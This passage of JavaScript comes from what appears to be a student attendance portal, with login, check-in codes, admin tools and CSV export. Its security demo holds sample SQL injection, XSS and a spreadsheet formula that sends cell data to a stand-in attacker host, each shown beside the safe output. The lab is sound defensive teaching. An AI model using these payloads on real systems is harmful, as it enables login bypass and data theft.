  ['Admin', 'Reset a user password, then log in with the new one', 'New password works, old one stops working'],
  ['Roster', 'Use "Mark remaining absent" on an open session', 'Only students without a mark change'],
  ['Database', 'Run node server.js, register a student, stop and restart the server, log in again', 'Account and records are still there'],
  ['Database', 'Register the same email twice', 'Second attempt refused; only one row in the users table'],
  ['Database', 'Open data/attend.sqlite and inspect the tables', 'Passwords appear only as salted hashes'],
  ['Database', 'Run npm test', 'Round-trip, rollback, constraint and injection tests pass']
];

async function resetPw(id, w) {
  const pw = prompt('Enter a temporary password for this user (8+ characters with upper case, lower case and a number). Tell them to change it after logging in.');
  if (pw === null) return;
  if (!vPw(pw)) { flash.err = 'Password needs 8+ characters with upper case, lower case and a number.'; return render(true); }
  const salt = newSalt(), hash = await hashPw(pw, salt);
  const email = tx(d => { const x = uOf(d, id); if (!x) return null; x.salt = salt; x.hash = hash; x.fails = 0; x.lock = 0; return x.email; });
  if (email) { audit('Password reset for ' + email, w.email); flash.ok = 'Password reset for ' + email + '.'; } else flash.err = 'User not found.';
  render(true);
}
/* ---------- bindings ---------- */
const BIND = {
  login() {
    $('#f').onsubmit = async ev => {
      ev.preventDefault();
      const e = $('#e').value.trim().toLowerCase(), p = $('#p').value;
      if (!vEmail(e) || !p) return show('m', 'Enter a valid email and password.');
      db = load() || db;
      const x = db.users.find(u => u.email === e), bad = 'Invalid email or password.';
      if (x && x.lock > Date.now()) return show('m', 'Too many attempts. Try again in a minute.');
      const h = await hashPw(p, x ? x.salt : newSalt());   /* always hash: same timing whether or not the account exists */
      if (!x || !x.active || !safeEq(h, x.hash)) {
        tx(d => { const y = d.users.find(u => u.email === e); if (y) { y.fails = (y.fails || 0) + 1; if (y.fails >= 5) { y.lock = Date.now() + 60000; y.fails = 0; } } });
        audit(x && !x.active ? 'Blocked login (disabled account)' : 'Failed login', e);
        return show('m', bad);
      }
      tx(d => { const y = d.users.find(u => u.id === x.id); y.fails = 0; y.lock = 0; });
      sset({ uid: x.id, tok: uid(), exp: Date.now() + IDLE }); audit('Login', e);
      flash.ok = 'Welcome back!'; go('#/dashboard');
    };
  },
  register() {
    $('#f').onsubmit = async ev => {
      ev.preventDefault();
      const n = $('#n').value.trim(), m = $('#m').value.trim(), e = $('#e').value.trim().toLowerCase(), p = $('#p').value;
      if (!vName(n)) return show('msg', 'Enter a valid name (2–50 characters, no < or >).');
      if (!vMatric(m)) return show('msg', 'Enter a valid student ID (4–20 letters, digits, / or -).');
      if (!vEmail(e)) return show('msg', 'Enter a valid email address.');
      if (!vPw(p)) return show('msg', 'Password needs 8+ characters with upper, lower and a number.');
      if (p !== $('#p2').value) return show('msg', 'Passwords do not match.');
      if (!$('#ok').checked) return show('msg', 'Please confirm you have read the privacy notice.');
      const salt = newSalt(), hash = await hashPw(p, salt);
      const added = tx(d => {
        if (d.users.some(u => u.email === e || (u.matric && u.matric.toLowerCase() === m.toLowerCase()))) return false;
        d.users.push(Object.assign(buildUser({ name: n, email: e, matric: m }), { salt, hash })); return true;
      });
      if (!added) return show('msg', 'Unable to register with these details.');   /* no hint about which field clashed */
      audit('Registered', e); flash.ok = 'Account created. Please log in.'; go('#/login');
    };
  },
  setup() {
    $('#f').onsubmit = async ev => {
      ev.preventDefault();
      const n = $('#n').value.trim(), e = $('#e').value.trim().toLowerCase(), p = $('#p').value;
      if (!vName(n) || !vEmail(e)) return show('m', 'Enter a valid name and email.');
      if (!vPw(p)) return show('m', 'Password needs 8+ characters with upper, lower and a number.');
      const salt = newSalt(), hash = await hashPw(p, salt);
      const ok = tx(d => { if (d.users.some(x => x.role === 'admin')) return false; d.users.push(Object.assign(buildUser({ name: n, email: e }), { role: 'admin', salt, hash })); return true; });
      if (!ok) { flash.err = 'Setup is already complete.'; return go('#/login'); }
      audit('First administrator created', e); flash.ok = 'Administrator created. Please log in.'; go('#/login');
    };
  },
  profile() {
    $('#fn').onsubmit = act((ev, w) => { ev.preventDefault(); const n = $('#n').value.trim(); if (!vName(n)) return show('m1', 'Invalid name.'); tx(d => { uOf(d, w.id).name = n; }); audit('Name changed', w.email); show('m1', 'Saved.', 1); });
    $('#fp').onsubmit = act(async (ev, w) => {
      ev.preventDefault();
      if (!safeEq(await hashPw($('#cp').value, w.salt), w.hash)) return show('m2', 'Current password is incorrect.');
      if (!vPw($('#np').value)) return show('m2', 'New password is too weak.');
      const salt = newSalt(), hash = await hashPw($('#np').value, salt);
      tx(d => { const y = uOf(d, w.id); y.salt = salt; y.hash = hash; });
      audit('Password changed', w.email); $('#cp').value = $('#np').value = ''; show('m2', 'Password updated.', 1);
    });
  },
  courses(u) {
    $('#app').onclick = act((e, w) => {
      const b = e.target.closest('button'); if (!b) return;
      if (b.dataset.en && w.role === 'student') { tx(d => { if (cOf(d, b.dataset.en) && !d.enrol.some(x => x.cid === b.dataset.en && x.sid === w.id)) d.enrol.push({ cid: b.dataset.en, sid: w.id }); }); audit('Enrolled', w.email); render(true); }
      if (b.dataset.un && w.role === 'student') { tx(d => { d.enrol = d.enrol.filter(x => !(x.cid === b.dataset.un && x.sid === w.id)); }); audit('Left course', w.email); render(true); }
      if (b.dataset.dc && w.role === 'admin' && confirm('Delete this course and all of its attendance records?')) {
        tx(d => { const ids = new Set(d.sessions.filter(s => s.cid === b.dataset.dc).map(s => s.id)); d.courses = d.courses.filter(c => c.id !== b.dataset.dc); d.enrol = d.enrol.filter(x => x.cid !== b.dataset.dc); d.sessions = d.sessions.filter(s => !ids.has(s.id)); d.marks = d.marks.filter(m => !ids.has(m.sid)); d.excuses = d.excuses.filter(x => !ids.has(x.sid)); });
        audit('Course deleted', w.email); render(true);
      }
    });
    $('#app').onchange = act((e, w) => {
      const s = e.target.closest('select[data-lc]'); if (!s || w.role !== 'admin') return;
      const ok = tx(d => { const c = cOf(d, s.dataset.lc), l = uOf(d, s.value); if (!c || (s.value && !(l && l.role === 'lecturer' && l.active))) return false; c.lid = s.value || null; return true; });
      audit(ok ? 'Lecturer reassigned' : 'Blocked reassignment', w.email); render(true);
    });
    $('#app').onsubmit = act(async (e, w) => {
      e.preventDefault(); const f = e.target;
      if (f.dataset.ns && w.role !== 'student') {
        const cid = f.dataset.ns, t = f.querySelector('input').value.trim(), dur = Number(f.querySelector('select').value);
        if (!vTitle(t)) return show('m', 'Session title must be 3–80 characters with no < or >.');
        if (!DURATIONS.includes(dur)) return show('m', 'Choose a valid duration.');
        const sid = tx(d => { const c = cOf(d, cid); if (!canManageCourse(w, c)) return null;
          let code; do { code = genCode(); } while (d.sessions.some(s => !finished(s) && s.code === code));
          const now = Date.now(), s = { id: uid(), cid, title: t, start: now, exp: now + dur * 60000, open: true, code }; d.sessions.unshift(s); return s.id; });
        if (!sid) { audit('Blocked session creation', w.email); return show('m', 'You cannot manage that course.'); }
        audit('Session opened', w.email); go('#/session?id=' + sid);
      }
      if (f.id === 'nc' && w.role === 'admin') {
        const code = $('#cc').value.trim().toUpperCase(), t = $('#ct').value.trim(), l = $('#cl').value;
        if (!vCourseCode(code)) return show('m', 'Course code looks like "CSC 401".');
        if (!vTitle(t)) return show('m', 'Title must be 3–80 characters with no < or >.');
        const r = tx(d => { if (d.courses.some(c => c.code === code)) return 'dup'; const lec = uOf(d, l); if (l && !(lec && lec.role === 'lecturer' && lec.active)) return 'bad'; d.courses.push({ id: uid(), code, title: t, lid: l || null, created: Date.now() }); return 'ok'; });
        if (r !== 'ok') return show('m', r === 'dup' ? 'That course code already exists.' : 'Choose a valid lecturer.');
        audit('Course created', w.email); render(true);
      }
    });
  },
  checkin(u) {
    $('#f').onsubmit = act((ev, w) => {
      ev.preventDefault();
      if (w.role !== 'student') return;
      const code = $('#c').value.trim();
      if (!vCode(code)) return show('m', 'Enter the 6-digit code.');
      const r = tx(d => {
        const x = uOf(d, w.id); if (x.clock > Date.now()) return 'locked';
        const mine = new Set(d.enrol.filter(e => e.sid === w.id).map(e => e.cid));
        const s = d.sessions.find(v => mine.has(v.cid) && codeValid(v, code));
        if (!s) { x.cfails = (x.cfails || 0) + 1; if (x.cfails >= 5) { x.cfails = 0; x.clock = Date.now() + 60000; } return 'bad'; }
        if (markOf(d, s.id, w.id)) return 'dup';
        x.cfails = 0; d.marks.push({ sid: s.id, uid: w.id, status: 'present', t: Date.now(), by: 'self' });
        return 'ok:' + (cOf(d, s.cid) || {}).code + ' · ' + s.title;
      });
      if (r === 'locked') { audit('Check-in locked', w.email); return show('m', 'Too many wrong codes. Wait a minute and try again.'); }
      if (r === 'bad') { audit('Failed check-in', w.email); return show('m', 'Invalid or expired code.'); }
      if (r === 'dup') return show('m', 'You are already marked for that session.');
      audit('Check-in', w.email); flash.ok = 'You are marked present: ' + r.slice(3); go('#/dashboard');
    });
  },
  attendance() {
    const f = $('#fx'); if (!f) return;
    f.onsubmit = act((ev, w) => {
      ev.preventDefault();
      const reason = $('#rs').value.trim(), sid = f.dataset.sid;
      if (!vReason(reason)) return show('m', 'Give a reason of 10–300 characters (no < or >).');
      const ok = tx(d => {
        const s = d.sessions.find(v => v.id === sid);
        if (!s || !d.enrol.some(e => e.cid === s.cid && e.sid === w.id) || !finished(s)) return false;
        const m = markOf(d, sid, w.id); if (m && m.status !== 'absent') return false;
        if (d.excuses.some(x => x.sid === sid && x.uid === w.id && x.status !== 'rejected')) return false;
        d.excuses.push({ id: uid(), sid, uid: w.id, reason, status: 'pending', t: Date.now() }); return true;
      });
      if (!ok) return show('m', 'That session cannot be excused.');
      audit('Excuse requested', w.email); flash.ok = 'Excuse request sent to your lecturer.'; go('#/attendance');
    });
  },
  session(u, q) {
    const id = q.get('id'), s0 = db.sessions.find(x => x.id === id);
    if (!s0) return;
    $('#app').onchange = act((e, w) => {
      const sel = e.target.closest('select[data-m]'); if (!sel || !STATUSES.includes(sel.value)) return;
      const r = tx(d => { const s = d.sessions.find(x => x.id === id), c = s && cOf(d, s.cid);
        if (!canManageCourse(w, c) || !d.enrol.some(x => x.cid === c.id && x.sid === sel.dataset.m)) return 'denied';
        const m = markOf(d, id, sel.dataset.m);
        if (m) { m.status = sel.value; m.by = 'lecturer'; m.t = Date.now(); } else d.marks.push({ sid: id, uid: sel.dataset.m, status: sel.value, t: Date.now(), by: 'lecturer' });
        return 'ok'; });
      audit(r === 'ok' ? 'Manual mark: ' + sel.value : 'Blocked manual mark', w.email); render(true);
    });
    $('#app').onclick = act((e, w) => {
      const b = e.target.closest('button'); if (!b) return;
      if (b.dataset.close || b.dataset.ext) {
        const r = tx(d => { const s = d.sessions.find(x => x.id === id); if (!s || !canManageCourse(w, cOf(d, s.cid))) return false;
          if (b.dataset.close) s.open = false; else if (!finished(s)) s.exp += 5 * 60000; return true; });
        audit(r ? (b.dataset.close ? 'Session closed' : 'Session extended') : 'Blocked session change', w.email); render(true);
      }
      if (b.dataset.bulk && STATUSES.includes(b.dataset.bulk)) {
        const n = tx(d => { const s = d.sessions.find(x => x.id === id), c = s && cOf(d, s.cid); if (!canManageCourse(w, c)) return -1; let k = 0;
          d.enrol.filter(x => x.cid === c.id).forEach(x => { if (!markOf(d, id, x.sid)) { d.marks.push({ sid: id, uid: x.sid, status: b.dataset.bulk, t: Date.now(), by: 'lecturer' }); k++; } }); return k; });
        audit(n < 0 ? 'Blocked bulk mark' : 'Bulk mark ' + b.dataset.bulk + ' (' + n + ')', w.email); render(true); return;
      }
      if (b.dataset.csv) {
        const s = db.sessions.find(x => x.id === id), c = s && cOf(db, s.cid); if (!canManageCourse(w, c)) return;
        download(c.code + '_' + s.title, [['Student ID', 'Name', 'Email', 'Status', 'Recorded by', 'Time']].concat(studentsOf(db, c.id).map(st => { const m = markOf(db, id, st.id); return [st.matric, st.name, st.email, statusOf(db, s, st.id), m ? m.by : '', m ? fmt(m.t) : '']; })));
        audit('CSV export (session)', w.email);
      }
    });
    if (!finished(s0)) {
      const upd = () => { const left = Math.max(0, Math.round((s0.exp - Date.now()) / 1000)), el = $('#cd'); if (el) el.textContent = clock(left); if (left <= 0) { clearTick(); render(true); } };
      upd(); tick = setInterval(upd, 1000);
    }
  },
  report(u) {
    const cs = $('#cs'); if (!cs) return;
    cs.onchange = () => go('#/report?cid=' + encodeURIComponent(cs.value));
    $('#app').onclick = act((e, w) => {
      const b = e.target.closest('button[data-csv]'); if (!b) return;
      const c = mineCourses(db, w).find(x => x.id === b.dataset.csv); if (!c) return;
      const ss = sessOf(db, c.id).reverse();
      download(c.code + '_report', [['Student ID', 'Name', 'Email'].concat(ss.map(s => fmtD(s.start) + ' ' + s.title), ['Attended', 'Absent', 'Excused', 'Rate %'])]
        .concat(studentsOf(db, c.id).map(st => { const sts = ss.map(s => statusOf(db, s, st.id)), r = rateOf(sts); return [st.matric, st.name, st.email].concat(sts, [r.present + r.late, r.absent, r.excused, r.rate ?? '']); })));
      audit('CSV export (report)', w.email);
    });
  },
  excuses() {
    $('#app').onclick = act((e, w) => {
      const b = e.target.closest('button'); const id = b && (b.dataset.ap || b.dataset.rj); if (!id) return;
      const approve = !!b.dataset.ap;
      const ok = tx(d => { const x = d.excuses.find(v => v.id === id && v.status === 'pending'), s = x && d.sessions.find(v => v.id === x.sid);
        if (!s || !canManageCourse(w, cOf(d, s.cid))) return false;
        x.status = approve ? 'approved' : 'rejected'; x.by = w.id;
        if (approve) { const m = markOf(d, s.id, x.uid); if (m) { m.status = 'excused'; m.by = 'lecturer'; m.t = Date.now(); } else d.marks.push({ sid: s.id, uid: x.uid, status: 'excused', t: Date.now(), by: 'lecturer' }); }
        return true; });
      audit(ok ? (approve ? 'Excuse approved' : 'Excuse rejected') : 'Blocked excuse decision', w.email); render(true);
    });
  },
  users() {
    $('#nu').onsubmit = act(async (ev, w) => {
      ev.preventDefault(); if (w.role !== 'admin') return;
      const n = $('#un').value.trim(), e = $('#ue').value.trim().toLowerCase(), r = $('#ur').value, m = $('#um').value.trim(), p = $('#up').value;
      if (!vName(n) || !vEmail(e)) return show('m', 'Enter a valid name and email.');
      if (!['student', 'lecturer', 'admin'].includes(r)) return show('m', 'Invalid role.');
      if (r === 'student' && !vMatric(m)) return show('m', 'Students need a valid student ID.');
      if (!vPw(p)) return show('m', 'Temporary password needs 8+ characters with upper, lower and a number.');
      const salt = newSalt(), hash = await hashPw(p, salt);
      const ok = tx(d => { if (d.users.some(x => x.email === e || (m && x.matric && x.matric.toLowerCase() === m.toLowerCase()))) return false; d.users.push(Object.assign(buildUser({ name: n, email: e, matric: r === 'student' ? m : '' }), { role: r, salt, hash })); return true; });
      if (!ok) return show('m', 'Unable to create an account with these details.');
      audit('User created (' + r + ')', w.email); render(true);
    });
    $('#app').onchange = act((e, w) => {
      const s = e.target.closest('select[data-role]'); if (!s || w.role !== 'admin') return;
      const r = tx(d => { const x = uOf(d, s.dataset.role); if (!x || x.id === w.id || !['student', 'lecturer', 'admin'].includes(s.value)) return 'bad';
        if (isLastAdmin(d, x.id) && s.value !== 'admin') return 'last'; if (d.courses.some(c => c.lid === x.id) && s.value !== 'lecturer') return 'busy';
        x.role = s.value; return 'ok:' + x.email; });
      audit(r.startsWith('ok') ? 'Role changed → ' + s.value + ' (' + r.slice(3) + ')' : 'Blocked role change', w.email);
      if (!r.startsWith('ok')) flash.err = r === 'last' ? 'You cannot demote the last administrator.' : r === 'busy' ? 'Reassign this lecturer\'s courses first.' : 'Role change refused.';
      render(true);
    });
    $('#app').onclick = act((e, w) => {
      const b = e.target.closest('button'); if (!b || w.role !== 'admin') return;
      if (b.dataset.rp) { if (b.dataset.rp !== w.id) resetPw(b.dataset.rp, w); return; }
      const id = b.dataset.tg || b.dataset.ul || b.dataset.del; if (!id || id === w.id) return;
      let r = 'ok';
      if (b.dataset.del && !confirm('Delete this user and all of their attendance records?')) return;
      r = tx(d => { const x = uOf(d, id); if (!x) return 'bad';
        if (b.dataset.tg) { if (x.active && isLastAdmin(d, id)) return 'last'; x.active = !x.active; return 'ok:' + (x.active ? 'Enabled ' : 'Disabled ') + x.email; }
        if (b.dataset.ul) { x.lock = 0; x.fails = 0; x.clock = 0; x.cfails = 0; return 'ok:Unlocked ' + x.email; }
        if (isLastAdmin(d, id) || (x.role === 'admin' && d.users.filter(v => v.role === 'admin').length === 1)) return 'last';
        if (d.courses.some(c => c.lid === id)) return 'busy';
        d.users = d.users.filter(v => v.id !== id); d.enrol = d.enrol.filter(v => v.sid !== id); d.marks = d.marks.filter(v => v.uid !== id); d.excuses = d.excuses.filter(v => v.uid !== id);
        return 'ok:Deleted ' + x.email; });
      if (r.startsWith('ok')) audit(r.slice(3), w.email); else { audit('Blocked user change', w.email); flash.err = r === 'last' ? 'You cannot remove or disable the last administrator.' : r === 'busy' ? 'Reassign this lecturer\'s courses first.' : 'Action refused.'; }
      render(true);
    });
  },
  students() {
    $('#app').onclick = act((e, w) => {
      if (!e.target.closest('button[data-csv]')) return;
      download('students', [['Student ID', 'Name', 'Email', 'Courses', 'Attended', 'Total', 'Rate %']].concat(studentsFor(db, w).map(x => { const o = overallFor(db, w, x.id); return [x.matric, x.name, x.email, visCourses(db, w, x.id).map(c => c.code).join(' '), o.present + o.late, o.total, o.rate ?? '']; })));
      audit('CSV export (students)', w.email);
    });
  },
  student(u, q) {
    $('#app').onclick = act((e, w) => {
      const st = db.users.find(x => x.id === q.get('id'));
      if (!e.target.closest('button[data-csv]') || !st || !canViewStudent(db, w, st.id)) return;
      const rows = [['Date', 'Course', 'Session', 'Status', 'Recorded by']];
      visCourses(db, w, st.id).forEach(c => sessOf(db, c.id).forEach(s => { const m = markOf(db, s.id, st.id); rows.push([fmt(s.start), c.code, s.title, statusOf(db, s, st.id), m ? m.by : '']); }));
      download(st.name + '_attendance', rows); audit('CSV export (student record)', w.email);
    });
  },
  audit() {
    $('#app').onclick = act((e, w) => {
      if (w.role !== 'admin' || !e.target.closest('button[data-csv]')) return;
      download('audit_log', [['Time', 'Event', 'User']].concat(db.log.map(l => [fmt(l.t), l.ev, l.who]))); audit('CSV export (audit log)', w.email);
    });
  },
  security() {
    const SAMPLES = ["' OR '1'='1\"; --  <img src=x onerror=alert(1)>", "admin@ncc.edu' --", '<script>alert(document.cookie)</script>', '=HYPERLINK("http://evil.example/?"&A1,"Click")'];
    $('#x').value = SAMPLES[0];
    $('#sample').onchange = () => { $('#x').value = SAMPLES[Number($('#sample').value)] || SAMPLES[0]; };
    $('#lab').onclick = () => {
      const x = $('#x').value, q = paramQuery(x);
      $('#out').innerHTML = `<h4 class="bad">${ic('x')} Vulnerable (string concatenation)</h4><pre>${esc("SELECT * FROM users WHERE email = '" + x + "' AND active = 1")}</pre><p class="mut">The quote closes the string and the rest becomes SQL: login bypass.</p><h4 class="good">${ic('check')} Protected (parameterised)</h4><pre>${esc(q.sql)}\nparams: ${esc(JSON.stringify(q.params))}</pre><h4 class="bad">${ic('x')} Unsafe HTML output would be</h4><pre>${esc('<p>Hello ' + x + '</p>')}</pre><h4 class="good">${ic('check')} XSS-safe output</h4><pre>${esc(esc(x))}</pre><p class="mut">Rendered as harmless text, so no tag ever executes.</p><h4 class="good">${ic('check')} Safe CSV cell</h4><pre>${esc(csvCell(x))}</pre><p class="mut">A leading <code>=</code> <code>+</code> <code>-</code> <code>@</code> gets an apostrophe so Excel/Sheets won't run it as a formula.</p>`;
    };
  },
  testing() {
    const tb = $('#tr'), draw = rows => { tb.innerHTML = rows; };
    draw(TESTS.map(t => `<tr><td>${esc(t[0])}</td><td>${esc(t[1])}</td><td>—</td><td class="TBV">Not run</td></tr>`).join(''));
    $('#run').onclick = async () => {
      const rows = []; let pass = 0;
      for (const t of TESTS) { let a; try { a = await t[2](); } catch (e) { a = 'Error'; } const ok = a === t[1]; if (ok) pass++;
        rows.push(`<tr><td>${esc(t[0])}</td><td>${esc(t[1])}</td><td>${esc(a)}</td><td class="${ok ? 'Pass' : 'Fail'}">${ok ? 'Pass' : 'Fail'}</td></tr>`); }
      draw(rows.join('')); $('#sum').textContent = pass + ' of ' + TESTS.length + ' passed';
    };
  }
};

/* ---------- start ---------- */
addEventListener('hashchange', () => render());
addEventListener('storage', e => { if (e.key === KEY && ['session', 'dashboard', 'report', 'excuses'].includes(route().p)) render(true); });
setInterval(() => { const s = sget(); if (s && !sessOK(s)) render(); }, 15000);
setInterval(async () => { if (remote && await pull() && ['session', 'dashboard', 'report', 'excuses', 'checkin'].includes(route().p)) render(true); }, 4000);   /* pick up changes made on other devices */   /* idle timeout kicks in even without clicks */
(async () => {
  try {
    if (!window.crypto || !crypto.subtle) throw new Error('Web Crypto is unavailable here. Open the site over https:// or http://localhost.');
    await pull(); await seed(); await render();
  } catch (e) {
    $('#app').innerHTML = '<div class="msg err" role="alert">Portal failed to start: ' + esc(e.message) + '</div><p><a class="btn" href="index.html">← Back to home</a></p>';
  }
})();
